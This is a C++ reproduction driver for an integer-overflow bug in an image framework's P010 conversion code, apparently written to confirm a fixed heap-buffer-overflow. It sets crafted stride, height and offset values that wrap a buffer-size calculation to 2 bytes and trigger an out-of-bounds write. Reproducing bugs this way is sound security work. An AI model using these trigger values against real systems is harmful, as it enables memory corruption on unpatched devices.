/* Reproduction driver for the image_framework P010 intermediate-buffer budget wrap
 * (CWE-190 -> CWE-787, heap-buffer-overflow write).
 *
 * Case: image_framework_p010_budget_wrap
 * Defect: foundation/multimedia/image_framework/frameworks/innerkitsimpl/converter/src/
 *   image_format_convert_utils.cpp (本地 2026-12-10 01:22 检出，修复前)
 *   L770-771: midBufferSize = (size_t(uvOffset) + size_t(uvStride) * uvHeight) * TWO_SLICES;
 *             with uvStride=0x80000001, uvHeight=0xFFFFFFFE, uvOffset=3 the 64-bit product
 *             wraps to 3 + (2^31+1)(2^32-2) = 2^63+1, times 2 -> 2 (mod 2^64).
 *   L772:     == 0 / > 600MB check passes because midBufferSize == 2.
 *   L777:     new(std::nothrow) uint8_t[midBufferSize]() allocates a 2-byte heap block.
 *   L782 -> L166-168: NV12P010ToNV21P010SoftDecode writes dst[i] = src[i] for i < uvOffset
 *             (= 3) as uint16_t -> dst[1] at offset 2..3 overflows the 2-byte block.
 *   L318-330: YuvP010ToRGB10 has the same budget expression and swap call.
 *
 * Upstream fix: abcf51c4 (2026-12-10 18:38) + dbbfec05 (2026-12-10 19:11), present in
 * gitcode master 08b939bc (CheckP010IntermediateBudget + uvSamples guard).
 *
 * Build: bash tools/harness/repro/image_p010/build.sh [control]
 */
#include "shim.h"

#include <cstring>

namespace OHOS {
namespace Media {

/* SoftDecode (ffmpeg/libyuv backend) stand-in: the trigger aborts in the swap helper
 * before reaching it; the control path only checks that the function returns true. */
static bool SoftDecode(const SrcConvertParam &, const DestConvertParam &)
{
    return true;
}

#include "extracted.inc"

}  // namespace Media
}  // namespace OHOS

using namespace OHOS::Media;

static int run_case(bool control)
{
    alignas(16) uint8_t src[64];
    alignas(16) uint8_t dstBuf[64];
    (void)memset(src, 0x11, sizeof(src));
    (void)memset(dstBuf, 0, sizeof(dstBuf));

    YUVDataInfo info;
    info.imageSize = {2, 2};
    info.yWidth = 2;
    info.yHeight = 2;
    info.yStride = 2;
    info.uvWidth = 1;
    if (control) {
        info.uvStride = 2;
        info.uvHeight = 1;
        info.uvOffset = 4;
    } else {
        info.uvStride = (UINT32_MAX / 2) + 2;  /* 0x80000001 */
        info.uvHeight = UINT32_MAX - 1;        /* 0xFFFFFFFE */
        info.uvOffset = 3;                     /* 0x00000003 */
    }

    DestConvertInfo dest;
    dest.width = 2;
    dest.height = 2;
    dest.format = PixelFormat::NV12;
    dest.allocType = AllocatorType::SHARE_MEM_ALLOC;
    dest.buffer = dstBuf;
    dest.bufferSize = sizeof(dstBuf);

    const size_t wrapped =
        (static_cast<size_t>(info.uvOffset) + static_cast<size_t>(info.uvStride) * info.uvHeight) * TWO_SLICES;
    fprintf(stderr,
        "[run] %s uvStride=0x%08X uvHeight=0x%08X uvOffset=%u -> midBufferSize=%zu\n",
        control ? "control" : "trigger", info.uvStride, info.uvHeight, info.uvOffset, wrapped);
    fflush(stderr);

    bool ok = YuvP010ToYuv(src, info, PixelFormat::YCRCB_P010, dest, PixelFormat::NV12);
    fprintf(stderr, "[run] YuvP010ToYuv returned %s\n", ok ? "true" : "false");
    fflush(stderr);
    return ok ? 0 : 1;
}

int main(int argc, char **argv)
{
    const bool control = (argc > 1 && strcmp(argv[1], "control") == 0);
    return run_case(control);
}
